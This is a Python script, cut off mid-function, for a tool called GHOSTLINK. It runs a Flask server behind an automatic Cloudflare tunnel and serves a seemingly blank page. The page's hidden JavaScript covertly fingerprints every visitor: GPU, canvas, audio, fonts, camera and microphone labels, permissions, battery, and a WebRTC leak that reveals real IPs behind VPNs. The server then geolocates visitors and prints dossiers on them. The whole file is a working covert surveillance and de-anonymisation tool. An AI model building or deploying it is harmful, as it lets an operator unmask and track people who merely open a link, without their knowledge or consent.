#!/usr/bin/env python3
# ==========================================
#   GHOSTLINK v4.0 - PRODUCTION
#   Fixed shutdown · Clean layout · Deep FP
#   In-memory only · Auto-tunnel · Fast
# ==========================================

import os
import sys
import json
import time
import uuid
import shutil
import signal
import socket
import threading
import subprocess
import logging
import re
import urllib.request
from datetime import datetime
from collections import defaultdict
from flask import Flask, request, Response

# ==========================================
#   COLORS
# ==========================================
class C:
    E   = '\033'
    RED = f'{E}[0;31m'
    GRN = f'{E}[0;32m'
    YEL = f'{E}[1;33m'
    BLU = f'{E}[0;34m'
    MAG = f'{E}[0;35m'
    CYN = f'{E}[0;36m'
    WHT = f'{E}[1;37m'
    DIM = f'{E}[2m'
    B   = f'{E}[1m'
    UL  = f'{E}[4m'
    NC  = f'{E}[0m'

# ==========================================
#   SAFE PRINT HELPERS  (defined before any use)
# ==========================================
PRINT_LOCK = threading.Lock()

def _out(text):
    with PRINT_LOCK:
        try:
            sys.stdout.write(text)
            sys.stdout.flush()
        except Exception:
            pass

def _line(text=""):
    _out(text + "\n")

def ok(m):    _line(f"  {C.GRN}✓{C.NC} {m}")
def err(m):   _line(f"  {C.RED}✘{C.NC} {m}")
def info(m):  _line(f"  {C.DIM}·{C.NC} {m}")
def warn(m):  _line(f"  {C.YEL}!{C.NC} {m}")
def blank():  _line("")

def hr(w=64, color=None):
    color = color or C.DIM
    _line(f"  {color}{'─' * w}{C.NC}")

def header(title, color=None):
    color = color or C.GRN
    _line("")
    _line(f"  {color}{C.B}╭─ {title} {'─' * (58 - len(title))}╮{C.NC}")

def footer():
    _line(f"  {C.DIM}╰{'─' * 60}╯{C.NC}")

def field(label, value, lw=10, color=None, sub=None):
    """Aligned label/value pair."""
    color = color or C.WHT
    _line(f"    {C.DIM}{label:<{lw}}{C.NC} {color}{value}{C.NC}")
    if sub:
        _line(f"    {C.DIM}{'':<{lw}} {sub}{C.NC}")

# ==========================================
#   STATE
# ==========================================
STATE = {
    "start": time.time(),
    "hits": {},
    "beacons": defaultdict(list),
    "hits_total": 0,
    "unique_ips": set(),
}
STATE_LOCK = threading.Lock()

SHUTTING_DOWN = threading.Event()

# ==========================================
#   GEO — cached + async
# ==========================================
_ip_cache = {}
_ip_cache_lock = threading.Lock()

def _is_private(ip):
    if not ip: return True
    return ip.startswith(('127.', '192.168.', '10.', '172.16.', '172.17.',
                          '172.18.', '172.19.', '172.2', '172.3', '::1',
                          'fe80', 'fc', 'fd'))

def ip_geo_fetch(ip):
    if _is_private(ip):
        return None
    try:
        url = (f"http://ip-api.com/json/{ip}"
               f"?fields=status,country,countryCode,regionName,city,zip,"
               f"lat,lon,timezone,isp,org,as,asname,reverse,mobile,proxy,"
               f"hosting,query")
        req = urllib.request.Request(url, headers={"User-Agent": "curl/8.0"})
        with urllib.request.urlopen(req, timeout=4) as r:
            d = json.loads(r.read().decode())
            if d.get('status') == 'success':
                return d
    except Exception:
        pass
    return None

def prefetch_ip(ip):
    if _is_private(ip): return
    with _ip_cache_lock:
        if ip in _ip_cache: return
    def _fetch():
        result = ip_geo_fetch(ip)
        with _ip_cache_lock:
            _ip_cache[ip] = result
    threading.Thread(target=_fetch, daemon=True).start()

def real_ip(req):
    for h in ('CF-Connecting-IP', 'X-Forwarded-For', 'X-Real-IP'):
        if h in req.headers:
            v = req.headers[h]
            return v.split(',')[0].strip() if ',' in v else v
    return req.remote_addr

# ==========================================
#   PARSERS
# ==========================================
def guess_os(ua):
    ua = (ua or "").lower()
    if "windows nt 10" in ua:  return "Windows 10/11"
    if "windows nt"    in ua:  return "Windows"
    if "iphone"        in ua:  return "iOS"
    if "ipad"          in ua:  return "iPadOS"
    if "mac os x"      in ua:  return "macOS"
    if "android"       in ua:  return "Android"
    if "cros"          in ua:  return "ChromeOS"
    if "linux"         in ua:  return "Linux"
    return "?"

def guess_browser(ua):
    ua = (ua or "").lower()
    if "edg/"        in ua: return "Edge"
    if "opr/"        in ua: return "Opera"
    if "chrome/"     in ua and "chromium" not in ua: return "Chrome"
    if "firefox/"    in ua: return "Firefox"
    if "safari/"     in ua and "chrome" not in ua: return "Safari"
    return "?"

def fmt_bytes(n):
    if n is None: return "?"
    n = float(n)
    for unit in ("B", "KB", "MB", "GB", "TB"):
        if n < 1024: return f"{n:.1f}{unit}"
        n /= 1024
    return f"{n:.1f}PB"

def fmt_dur(sec):
    if sec is None or sec < 0: return "?"
    sec = int(sec)
    if sec < 60: return f"{sec}s"
    if sec < 3600: return f"{sec//60}m{sec%60}s"
    return f"{sec//3600}h{(sec%3600)//60}m"

# ==========================================
#   FLASK APP
# ==========================================
app = Flask(__name__)

BLANK_HTML = r"""<!DOCTYPE html>
<html><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="referrer" content="unsafe-url">
<title>.</title>
<link rel="icon" href="data:,">
<style>html,body{margin:0;padding:0;background:#fff;overflow:hidden;width:100%;height:100%;}</style>
</head><body><script>
(function(){
"use strict";
var T0=performance.timeOrigin||Date.now();

function send(t,p){
  try{
    var b=JSON.stringify(p);
    if(t==="leave"&&navigator.sendBeacon){
      navigator.sendBeacon("/_c/"+t,new Blob([b],{type:"application/json"}));
    }else{
      var x=new XMLHttpRequest();
      x.open("POST","/_c/"+t,true);
      x.setRequestHeader("Content-Type","application/json");
      x.send(b);
    }
  }catch(e){}
}

// ============ EARLY — fires first tick ============
function early(){
  var d={};
  d.ua=navigator.userAgent;
  d.uaData=navigator.userAgentData||null;
  d.platform=navigator.platform||"";
  d.vendor=navigator.vendor||"";
  d.product=navigator.product||"";
  d.language=navigator.language;
  d.languages=navigator.languages||[];
  d.cookies=navigator.cookieEnabled;
  d.dnt=navigator.doNotTrack;
  d.online=navigator.onLine;
  d.cores=navigator.hardwareConcurrency||null;
  d.ram=navigator.deviceMemory||null;
  d.maxTouch=navigator.maxTouchPoints||0;
  d.pdfViewer=navigator.pdfViewerEnabled;
  d.webdriver=!!navigator.webdriver;
  d.touch=("ontouchstart"in window)||(navigator.maxTouchPoints>0);
  d.referrer=document.referrer||null;
  d.perfStart=T0;
  d.screen={
    w:screen.width,h:screen.height,
    aw:screen.availWidth,ah:screen.availHeight,
    dpr:window.devicePixelRatio,
    cd:screen.colorDepth,pd:screen.pixelDepth,
    orient:(screen.orientation&&screen.orientation.type)||null,
    angle:(screen.orientation&&screen.orientation.angle)||null
  };
  d.window={
    iw:innerWidth,ih:innerHeight,
    ow:outerWidth,oh:outerHeight,
    sx:screenX,sy:screenY
  };
  try{
    var intl=Intl.DateTimeFormat().resolvedOptions();
    d.timezone=intl.timeZone;
    d.tzOffset=new Date().getTimezoneOffset();
    d.locale=intl.locale;
    d.calendar=intl.calendar;
    d.numberingSystem=intl.numberingSystem;
    d.hourCycle=intl.hourCycle;
    d.dateString=new Date().toString();
  }catch(e){}
  d.elapsed=Date.now()-T0;
  send("early",d);
}

// ============ FINGERPRINT — next tick ============
function fingerprint(){
  var d={};

  // -------- WebGL full introspection --------
  try{
    var cv=document.createElement("canvas");
    var gl=cv.getContext("webgl")||cv.getContext("experimental-webgl");
    if(gl){
      var dbg=gl.getExtension("WEBGL_debug_renderer_info");
      var wgl={
        vendor:gl.getParameter(gl.VENDOR),
        renderer:gl.getParameter(gl.RENDERER),
        version:gl.getParameter(gl.VERSION),
        shading:gl.getParameter(gl.SHADING_LANGUAGE_VERSION),
        maxTex:gl.getParameter(gl.MAX_TEXTURE_SIZE),
        maxVP:gl.getParameter(gl.MAX_VIEWPORT_DIMS),
        maxRB:gl.getParameter(gl.MAX_RENDERBUFFER_SIZE),
        maxVS:gl.getParameter(gl.MAX_VERTEX_ATTRIBS),
        maxVU:gl.getParameter(gl.MAX_VERTEX_UNIFORM_VECTORS),
        maxFS:gl.getParameter(gl.MAX_FRAGMENT_UNIFORM_VECTORS),
        maxVary:gl.getParameter(gl.MAX_VARYING_VECTORS),
        maxCA:gl.getParameter(gl.MAX_COMBINED_TEXTURE_IMAGE_UNITS)
      };
      var attrs=gl.getContextAttributes()||{};
      wgl.antialias=attrs.antialias;
      wgl.depth=attrs.depth;
      wgl.stencil=attrs.stencil;
      wgl.premultiplied=attrs.premultipliedAlpha;
      wgl.preserve=attrs.preserveDrawingBuffer;
      var exts=gl.getSupportedExtensions()||[];
      wgl.extCount=exts.length;
      wgl.extensions=exts.slice(0,20);
      if(dbg){
        wgl.unmaskedVendor=gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL);
        wgl.unmaskedRenderer=gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
      }
      d.webgl=wgl;
    }
  }catch(e){}

  // -------- Canvas fingerprints (dual) --------
  try{
    var cv2=document.createElement("canvas");
    cv2.width=300;cv2.height=60;
    var ctx=cv2.getContext("2d");
    ctx.textBaseline="alphabetic";
    ctx.fillStyle="#f60";ctx.fillRect(100,1,62,20);
    ctx.fillStyle="#069";ctx.font="11pt Arial";
    ctx.fillText("Ghostlink fp 2026 #1",2,15);
    ctx.fillStyle="rgba(102,204,0,0.7)";ctx.font="18pt Times New Roman";
    ctx.fillText("Ghostlink fp 2026 #2",4,45);
    ctx.font="14pt Georgia";ctx.fillStyle="#903";
    ctx.fillText("Ghostlink fp 2026 #3",6,25);
    ctx.globalCompositeOperation="multiply";
    ctx.fillStyle="rgb(255,0,255)";
    ctx.beginPath();ctx.arc(50,50,50,0,Math.PI*2,true);ctx.fill();ctx.closePath();
    ctx.fillStyle="rgb(0,255,255)";
    ctx.beginPath();ctx.arc(100,50,50,0,Math.PI*2,true);ctx.fill();ctx.closePath();
    var grad=ctx.createLinearGradient(0,0,300,60);
    grad.addColorStop(0,"#fff");grad.addColorStop(.5,"#000");grad.addColorStop(1,"#f0f");
    ctx.fillStyle=grad;ctx.fillRect(0,0,300,5);
    ctx.font="16pt Arial";ctx.fillText("🔥☕🚀🎯",200,50);
    var url=cv2.toDataURL();
    var h=0x811c9dc5;
    for(var i=0;i<url.length;i++){h^=url.charCodeAt(i);h=(h*0x01000193)>>>0;}
    d.canvasHash=h.toString(16).padStart(8,"0");

    var cv3=document.createElement("canvas");
    cv3.width=100;cv3.height=30;
    var c3=cv3.getContext("2d");
    c3.font="10px monospace";c3.fillText("abc",1,15);
    c3.fillStyle="#333";c3.fillRect(50,5,20,20);
    var u3=cv3.toDataURL();
    var h3=0x811c9dc5;
    for(var j=0;j<u3.length;j++){h3^=u3.charCodeAt(j);h3=(h3*0x01000193)>>>0;}
    d.canvasHash2=h3.toString(16).padStart(8,"0");
  }catch(e){}

  // -------- Fonts (comprehensive) --------
  try{
    var fl=["Arial","Arial Black","Arial Narrow","Arial Rounded MT Bold","Arimo",
      "Bahnschrift","Bookman Old Style","Book Antiqua","Calibri","Cambria",
      "Cambria Math","Candara","Century Gothic","Comic Sans MS","Consolas",
      "Constantia","Corbel","Courier New","Ebrima","Franklin Gothic Medium",
      "Gabriola","Gadugi","Georgia","Helvetica","Helvetica Neue","Impact",
      "Ink Free","Javanese Text","Leelawadee UI","Lucida Console",
      "Lucida Sans Unicode","Malgun Gothic","Marlett","Microsoft Himalaya",
      "Microsoft JhengHei","Microsoft Sans Serif","Microsoft YaHei",
      "MingLiU-ExtB","Mongolian Baiti","MS Gothic","MV Boli","Myanmar Text",
      "Nirmala UI","Noto Sans","Palatino Linotype","Roboto","Segoe MDL2 Assets",
      "Segoe Print","Segoe Script","Segoe UI","Segoe UI Emoji","Segoe UI Historic",
      "Segoe UI Symbol","SimSun","Sitka","Sylfaen","Symbol","Tahoma",
      "Times New Roman","Trebuchet MS","Ubuntu","Verdana","Webdings",
      "Wingdings","Yu Gothic","SF Pro Text","SF Mono","Monaco","Menlo",
      "Droid Sans","DejaVu Sans","Liberation Sans","Cantarell","Fira Sans",
      "Ubuntu Mono","Roboto Mono","Baskerville","Copperplate","Didot"];
    var found=[];
    var s=document.createElement("span");
    s.style.fontSize="72px";
    s.style.position="absolute";
    s.style.left="-9999px";
    s.style.visibility="hidden";
    s.textContent="mmmmmmmmmmlli";
    document.body.appendChild(s);
    var bases=["monospace","sans-serif","serif"];
    var bw={};
    bases.forEach(function(b){s.style.fontFamily=b;bw[b]=s.offsetWidth;});
    fl.forEach(function(f){
      var hit=false;
      bases.forEach(function(b){
        s.style.fontFamily='"'+f+'",'+b;
        if(s.offsetWidth!==bw[b])hit=true;
      });
      if(hit)found.push(f);
    });
    s.remove();
    d.fonts=found;
    d.fontCount=found.length;
  }catch(e){}

  // -------- Plugins / MIMEs --------
  try{
    d.plugins=navigator.plugins?navigator.plugins.length:0;
    d.mimeTypes=navigator.mimeTypes?navigator.mimeTypes.length:0;
    var pl=[];
    if(navigator.plugins){
      for(var k=0;k<Math.min(navigator.plugins.length,10);k++)
        pl.push(navigator.plugins[k].name);
    }
    d.pluginList=pl;
  }catch(e){}

  // -------- Connection --------
  try{
    if(navigator.connection){
      var cn=navigator.connection;
      d.connection={
        type:cn.effectiveType,
        downlink:cn.downlink,
        downlinkMax:cn.downlinkMax,
        rtt:cn.rtt,
        saveData:cn.saveData
      };
    }
  }catch(e){}

  // -------- Feature support --------
  try{
    var cs=document.createElement("canvas");
    d.features={
      webgl2:!!cs.getContext("webgl2"),
      wasm:typeof WebAssembly==="object",
      sharedArrayBuffer:typeof SharedArrayBuffer!=="undefined",
      serviceWorker:"serviceWorker"in navigator,
      webRTC:!!window.RTCPeerConnection,
      webUSB:!!navigator.usb,
      webBluetooth:!!navigator.bluetooth,
      webGPU:!!navigator.gpu,
      gamepad:!!navigator.getGamepads,
      credentials:!!navigator.credentials,
      storage:!!navigator.storage,
      clipboard:!!navigator.clipboard,
      share:!!navigator.share,
      payment:!!window.PaymentRequest,
      wakeLock:!!navigator.wakeLock,
      idle:!!window.requestIdleCallback,
      broadcast:!!window.BroadcastChannel,
      notifications:"Notification"in window,
      vibration:!!navigator.vibrate,
      geolocation:!!navigator.geolocation,
      doNotTrack:navigator.doNotTrack,
      pdfViewer:!!navigator.pdfViewerEnabled
    };
    d.webp=cs.toDataURL("image/webp").indexOf("data:image/webp")===0;
  }catch(e){}

  // -------- Adblocker detection (dual) --------
  try{
    var b1=document.createElement("div");
    b1.className="ad-banner adsbox pub_300x250 pub_300x250m pub_728x90 text-ad textAd text_ad text_ads text-ads text-ad-links";
    b1.style.position="absolute";b1.style.height="10px";
    b1.style.width="10px";b1.style.top="-9999px";
    document.body.appendChild(b1);
    setTimeout(function(){
      d.adblocker=(b1.offsetHeight===0||b1.clientHeight===0);
      b1.remove();
      send("fingerprint",d);
    },80);
  }catch(e){send("fingerprint",d);}

  // -------- Permissions (silent query) --------
  try{
    if(navigator.permissions&&navigator.permissions.query){
      ["geolocation","notifications","camera","microphone",
       "clipboard-read","clipboard-write","accelerometer",
       "gyroscope","magnetometer","midi"].forEach(function(p){
        try{
          navigator.permissions.query({name:p}).then(function(r){
            send("perm",{name:p,state:r.state});
          }).catch(function(){});
        }catch(e){}
      });
    }
  }catch(e){}

  // -------- Media devices --------
  try{
    if(navigator.mediaDevices&&navigator.mediaDevices.enumerateDevices){
      navigator.mediaDevices.enumerateDevices().then(function(devs){
        var c={audioinput:0,audiooutput:0,videoinput:0};
        var labels={audioinput:[],audiooutput:[],videoinput:[]};
        devs.forEach(function(dv){
          if(c[dv.kind]!==undefined){
            c[dv.kind]++;
            if(dv.label&&labels[dv.kind])labels[dv.kind].push(dv.label);
          }
        });
        send("devices",{counts:c,labels:labels});
      }).catch(function(){});
    }
  }catch(e){}

  // -------- Storage --------
  try{
    if(navigator.storage&&navigator.storage.estimate){
      navigator.storage.estimate().then(function(e){
        send("storage",{quota:e.quota,usage:e.usage});
      }).catch(function(){});
    }
  }catch(e){}

  // -------- Performance --------
  try{
    var nav=performance.getEntriesByType?performance.getEntriesByType("navigation")[0]:null;
    var p={
      elapsed:Date.now()-T0,
      ttfb:nav?Math.round(nav.responseStart-nav.requestStart):null,
      dns:nav?Math.round(nav.domainLookupEnd-nav.domainLookupStart):null,
      connect:nav?Math.round(nav.connectEnd-nav.connectStart):null,
      tls:nav&&nav.secureConnectionStart?Math.round(nav.connectEnd-nav.secureConnectionStart):null,
      response:nav?Math.round(nav.responseEnd-nav.responseStart):null,
      domReady:nav?Math.round(nav.domContentLoadedEventEnd-nav.startTime):null,
      loadComplete:nav?Math.round(nav.loadEventEnd-nav.startTime):null,
      transferSize:nav?nav.transferSize:null
    };
    send("perf",p);
  }catch(e){}
}

// ============ AUDIO FP ============
function audio(){
  try{
    var AC=window.OfflineAudioContext||window.webkitOfflineAudioContext;
    if(!AC)return;
    var actx=new AC(1,44100,44100);
    var osc=actx.createOscillator();
    osc.type="triangle";osc.frequency.value=10000;
    var comp=actx.createDynamicsCompressor();
    comp.threshold.value=-50;comp.knee.value=40;
    comp.ratio.value=12;comp.attack.value=0;comp.release.value=0.25;
    osc.connect(comp);comp.connect(actx.destination);
    osc.start(0);actx.startRendering();
    actx.oncomplete=function(ev){
      var buf=ev.renderedBuffer.getChannelData(0);
      var sum=0;
      for(var i=4500;i<5000;i++)sum+=Math.abs(buf[i]);
      send("audio",{hash:sum.toFixed(8)});
    };
  }catch(e){}
}

// ============ WEBRTC LEAK ============
function webrtc(){
  try{
    var seen={};
    var pc=new RTCPeerConnection({iceServers:[
      {urls:"stun:stun.l.google.com:19302"},
      {urls:"stun:stun1.l.google.com:19302"}
    ]});
    pc.createDataChannel("");
    pc.onicecandidate=function(e){
      if(!e.candidate)return;
      var c=e.candidate.candidate;
      var m=c.match(/([0-9]{1,3}\.){3}[0-9]{1,3}/);
      if(m&&!seen[m[0]]){
        seen[m[0]]=true;
        send("webrtc",{ip:m[0]});
      }
    };
    pc.createOffer().then(function(o){return pc.setLocalDescription(o);}).catch(function(){});
    setTimeout(function(){try{pc.close();}catch(e){}},2500);
  }catch(e){}
}

// ============ BATTERY ============
function battery(){
  try{
    if(!navigator.getBattery)return;
    navigator.getBattery().then(function(b){
      send("battery",{
        level:Math.round(b.level*100),
        charging:b.charging,
        dt:b.dischargingTime,
        ct:b.chargingTime
      });
    }).catch(function(){});
  }catch(e){}
}

// Fire in order
early();
setTimeout(fingerprint,0);
setTimeout(audio,50);
setTimeout(webrtc,10);
setTimeout(battery,100);

// Visibility + leave
addEventListener("pagehide",function(){
  try{navigator.sendBeacon("/_c/leave",JSON.stringify({t:Date.now()}));}catch(e){}
});
addEventListener("visibilitychange",function(){
  if(document.visibilityState==="hidden"){
    try{navigator.sendBeacon("/_c/hidden",JSON.stringify({t:Date.now()}));}catch(e){}
  }
});
})();
</script></body></html>
"""

BLANK_BYTES = BLANK_HTML.encode('utf-8')

HEADERS = {
    "Content-Type": "text/html; charset=utf-8",
    "Cache-Control": "no-store, no-cache, must-revalidate, max-age=0",
    "Pragma": "no-cache",
    "Expires": "0",
    "X-Content-Type-Options": "nosniff",
    "Referrer-Policy": "unsafe-url",
    "Server": "nginx",
    "Permissions-Policy": "geolocation=*, camera=*, microphone=*",
    "Cross-Origin-Opener-Policy": "unsafe-none",
}

# ==========================================
#   ROUTES
# ==========================================
@app.route("/")
def index():
    hid = uuid.uuid4().hex[:8]
    ip  = real_ip(request)
    ua  = request.headers.get('User-Agent', '')
    ref = request.headers.get('Referer', '')
    lang= request.headers.get('Accept-Language', '')

    prefetch_ip(ip)

    with STATE_LOCK:
        STATE["hits"][hid] = {
            "ip": ip, "ua": ua, "referer": ref,
            "lang": lang, "time": datetime.now().isoformat()
        }
        STATE["hits_total"] += 1
        STATE["unique_ips"].add(ip)

    tprint_load(hid, ip, ua, ref, lang)

    # async geo print
    def delayed_geo():
        for _ in range(40):
            if SHUTTING_DOWN.is_set(): return
            with _ip_cache_lock:
                g = _ip_cache.get(ip)
            if g is not None:
                tprint_geo(ip, g)
                return
            time.sleep(0.1)
    threading.Thread(target=delayed_geo, daemon=True).start()

    return Response(BLANK_BYTES, headers=HEADERS)


@app.route("/_c/<btype>", methods=["POST"])
def collect(btype):
    try:
        data = request.get_json(force=True, silent=True) or {}
    except Exception:
        data = {}
    ip = real_ip(request)
    with STATE_LOCK:
        STATE["beacons"][ip].append({
            "time": datetime.now().isoformat(),
            "type": btype, "data": data
        })
    fn = BEACON_PRINTERS.get(btype)
    if fn:
        try: fn(ip, data)
        except Exception: pass
    return ("", 204)


@app.route("/favicon.ico")
def favicon():
    return ("", 204)


@app.route("/<path:path>")
def catch_all(path):
    return index()


# ==========================================
#   TERMINAL PRINTERS
# ==========================================
def _hit_pulse():
    for f in ("░", "▒", "▓", "█"):
        _out(f"\r  {C.GRN}{C.B}{f * 32}{C.NC}")
        time.sleep(0.02)
    _out(f"\r  {C.GRN}{'━' * 64}{C.NC}\n")

def tprint_load(hid, ip, ua, ref, lang):
    _hit_pulse()
    header(f"VISITOR {hid}", color=C.GRN)
    field("Time",   datetime.now().strftime('%H:%M:%S'), lw=10)
    field("IP",     ip, lw=10, color=C.CYN + C.B)
    if ref:
        field("From", ref[:72], lw=10, color=C.BLU)
    if lang:
        field("Accept", lang[:72], lw=10, color=C.DIM)
    field("UA", ua[:88], lw=10, color=C.DIM)

def tprint_geo(ip, g):
    loc = f"{g.get('city','?')}, {g.get('regionName','?')}, {g.get('country','?')}"
    _line(f"    {C.YEL}Geo{C.NC}      {C.WHT}{loc}{C.NC}")
    _line(f"    {C.YEL}ISP{C.NC}      {C.WHT}{g.get('isp','?')}{C.NC}  {C.DIM}({g.get('org','?')}){C.NC}")
    _line(f"    {C.YEL}ASN{C.NC}      {C.DIM}{g.get('as','?')}{C.NC}")
    _line(f"    {C.YEL}TZ{C.NC}       {C.DIM}{g.get('timezone','?')} · lat {g.get('lat')}, lon {g.get('lon')}{C.NC}")
    flags = []
    if g.get('proxy'):   flags.append(f"{C.RED}VPN/Proxy{C.NC}")
    if g.get('hosting'): flags.append(f"{C.YEL}Datacenter{C.NC}")
    if g.get('mobile'):  flags.append(f"{C.CYN}Mobile{C.NC}")
    if flags: _line("    " + " · ".join(flags))
    footer()

def tprint_early(ip, d):
    header("IDENTITY", color=C.MAG)
    os_s = guess_os(d.get('ua',''))
    br_s = guess_browser(d.get('ua',''))
    field("OS / Browser", f"{os_s} / {br_s}")
    scr = d.get('screen') or {}
    if scr:
        field("Screen", f"{scr.get('w')}×{scr.get('h')} @ {scr.get('dpr')}x · {scr.get('cd')}-bit · {scr.get('orient','?')}")
    win = d.get('window') or {}
    if win:
        field("Viewport", f"{win.get('iw')}×{win.get('ih')} (outer {win.get('ow')}×{win.get('oh')})")
    field("CPU / RAM", f"{d.get('cores','?')} cores · {d.get('ram','?')} GB")
    field("Timezone", f"{d.get('timezone','?')} (offset {d.get('tzOffset','?')} min)")
    field("Locale", f"{d.get('locale','?')} · {d.get('calendar','?')} · {d.get('numberingSystem','?')}")
    field("Language", ", ".join((d.get('languages') or [d.get('language','?')])[:4]))
    field("Platform", d.get('platform','?'))
    if d.get('webdriver'):
        _line(f"    {C.RED}⚠ WebDriver flag → automation detected{C.NC}")
    if d.get('dnt') and d.get('dnt') not in ("unspecified", "0", 0):
        _line(f"    {C.YEL}⚠ Do Not Track = {d['dnt']}{C.NC}")
    field("Elapsed", f"{d.get('elapsed','?')}ms", color=C.GRN)
    footer()

def tprint_fingerprint(ip, d):
    header("FINGERPRINT", color=C.MAG)

    wgl = d.get('webgl') or {}
    if wgl.get('unmaskedRenderer'):
        field("GPU", wgl['unmaskedRenderer'], color=C.CYN)
        field("GPU vendor", wgl.get('unmaskedVendor', '?'))
    elif wgl.get('renderer'):
        field("GPU", wgl['renderer'])

    if wgl:
        field("WebGL", f"maxTex={wgl.get('maxTex')} · exts={wgl.get('extCount')} · AA={'yes' if wgl.get('antialias') else 'no'}")

    ch = d.get('canvasHash')
    ch2 = d.get('canvasHash2')
    if ch:
        field("Canvas", f"{ch}  +{ch2}" if ch2 else ch, color=C.CYN)

    fonts = d.get('fonts') or []
    if fonts:
        preview = ", ".join(fonts[:8])
        more = f"  (+{len(fonts)-8})" if len(fonts) > 8 else ""
        field("Fonts", f"{len(fonts)}: {preview}{more}")

    conn = d.get('connection') or {}
    if conn:
        field("Network", f"{conn.get('type','?')} · {conn.get('downlink','?')} Mbps · {conn.get('rtt','?')}ms RTT")

    field("Plugins", f"{d.get('plugins','?')} · MIMEs {d.get('mimeTypes','?')}")

    if 'adblocker' in d:
        flag = f"{C.RED}YES{C.NC}" if d['adblocker'] else f"{C.GRN}no{C.NC}"
        _line(f"    {C.DIM}Adblock{C.NC}   {flag}")

    feat = d.get('features') or {}
    if feat:
        supported = [k for k, v in feat.items() if v is True]
        if supported:
            field("APIs", ", ".join(supported[:12]))

    if d.get('webp') is not None:
        field("WebP", "yes" if d['webp'] else "no")
    footer()

def tprint_perf(ip, d):
    header("TIMING", color=C.MAG)
    pieces = []
    if d.get('ttfb')      is not None: pieces.append(f"TTFB {d['ttfb']}ms")
    if d.get('dns')       is not None: pieces.append(f"DNS {d['dns']}ms")
    if d.get('tls')       is not None: pieces.append(f"TLS {d['tls']}ms")
    if d.get('response')  is not None: pieces.append(f"Resp {d['response']}ms")
    if d.get('domReady')  is not None: pieces.append(f"DOM {d['domReady']}ms")
    if d.get('loadComplete') is not None: pieces.append(f"Load {d['loadComplete']}ms")
    if pieces:
        field("Timings", " · ".join(pieces))
    if d.get('transferSize') is not None:
        field("Transfer", fmt_bytes(d['transferSize']))
    footer()

def tprint_webrtc(ip, d):
    ip_real = d.get('ip', '?')
    # Only warn if the leaked IP differs from what we already saw
    with STATE_LOCK:
        known = STATE["hits"].get(ip) or {}
        geo = None
        with _ip_cache_lock:
            for k, v in _ip_cache.items():
                if v and v.get('query') == ip_real:
                    geo = v; break
    if ip_real != ip:
        _line(f"  {C.RED}{C.B}⚠  WEBRTC LEAK{C.NC} {C.WHT}{ip_real}{C.NC} {C.DIM}(differs from proxy IP {ip}){C.NC}")
    else:
        _line(f"  {C.DIM}  · WebRTC IP matches proxy IP{C.NC}")

def tprint_battery(ip, d):
    lvl = d.get('level')
    if lvl is None:
        return
    chg = f"{C.GRN}⚡ charging{C.NC}" if d.get('charging') else f"{C.YEL}discharging{C.NC}"
    extra = ""
    if d.get('dt'): extra = f" · ~{fmt_dur(d['dt'])} left"
    elif d.get('ct'): extra = f" · ~{fmt_dur(d['ct'])} to full"
    _line(f"  {C.MAG}▸ Battery{C.NC}   {C.WHT}{lvl}%{C.NC} {chg}{extra}")

def tprint_devices(ip, d):
    c = d.get('counts') or {}
    labels = d.get('labels') or {}
    _line(f"  {C.MAG}▸ Devices{C.NC}   "
          f"{c.get('videoinput',0)} cam · "
          f"{c.get('audioinput',0)} mic · "
          f"{c.get('audiooutput',0)} spk")
    for kind in ('videoinput', 'audioinput'):
        for lb in (labels.get(kind) or [])[:2]:
            if lb:
                _line(f"    {C.DIM}{kind[:8]}{C.NC}  → {lb[:60]}")

def tprint_permission(ip, d):
    name = d.get('name', '?')
    state = d.get('state', '?')
    icon = {
        "granted": f"{C.GRN}✓",
        "denied":  f"{C.RED}✗",
        "prompt":  f"{C.DIM}·",
    }.get(state, "·")
    _line(f"    {icon}{C.NC} {C.DIM}perm{C.NC}   {name:<16} {state}")

def tprint_audio(ip, d):
    h = d.get('hash', '?') if isinstance(d, dict) else str(d)
    _line(f"  {C.MAG}▸ AudioFP{C.NC}   {C.CYN}{h}{C.NC}")

def tprint_storage(ip, d):
    q = d.get('quota') or 0
    u = d.get('usage') or 0
    _line(f"  {C.MAG}▸ Storage{C.NC}   {fmt_bytes(u)} used / {fmt_bytes(q)} quota")

def tprint_hidden(ip):
    _line(f"  {C.DIM}  · tab hidden — {ip}{C.NC}")

def tprint_leave(ip):
    _line(f"  {C.DIM}  · page closed — {ip}{C.NC}")
    _line("")

BEACON_PRINTERS = {
    "early":       tprint_early,
    "fingerprint": tprint_fingerprint,
    "webrtc":      tprint_webrtc,
    "battery":     tprint_battery,
    "devices":     tprint_devices,
    "perm":        tprint_permission,
    "audio":       tprint_audio,
    "storage":     tprint_storage,
    "perf":        tprint_perf,
    "hidden":      lambda ip, d: tprint_hidden(ip),
    "leave":       lambda ip, d: tprint_leave(ip),
}

# ==========================================
#   CLOUDFLARE TUNNEL
# ==========================================
class CloudflareTunnel:
    URL_RE = re.compile(r'https://[a-z0-9-]+\.trycloudflare\.com')
    def __init__(self, port):
        self.port = port
        self.proc = None
        self.url = None
        self.ready = threading.Event()

    def start(self):
        try:
            self.proc = subprocess.Popen(
                ["cloudflared", "tunnel", "--url", f"http://localhost:{self.port}",
                 "--no-autoupdate", "--protocol", "http2"],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1
            )
        except FileNotFoundError:
            err("cloudflared not found")
            return False
        def reader():
            try:
                for raw in self.proc.stdout:
                    m = self.URL_RE.search(raw)
                    if m and not self.url:
                        self.url = m.group(0)
                        self.ready.set()
            except Exception:
                pass
        threading.Thread(target=reader, daemon=True).start()
        return self.ready.wait(timeout=30)

    def stop(self):
        if self.proc:
            try:
                self.proc.terminate()
                self.proc.wait(timeout=3)
            except Exception:
                try: self.proc.kill()
                except Exception: pass

# ==========================================
#   MAIN
# ==========================================
def pick_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p

def spinner_step(label, delay):
    frames = ['⠋','⠙','⠹','⠸','⠼','⠴','⠦','⠧','⠇','⠏']
    start = time.time()
    i = 0
    while time.time() - start < delay:
        _out(f"\r  {C.CYN}{frames[i]}{C.NC} {label}...")
        i = (i + 1) % len(frames)
        time.sleep(0.06)
    _out(f"\r  {C.GRN}✓{C.NC} {label}{' ' * 40}\n")

def shutdown(sig=None, frame=None):
    if SHUTTING_DOWN.is_set():
        return
    SHUTTING_DOWN.set()
    _line("")
    warn("Shutting down...")
    try:
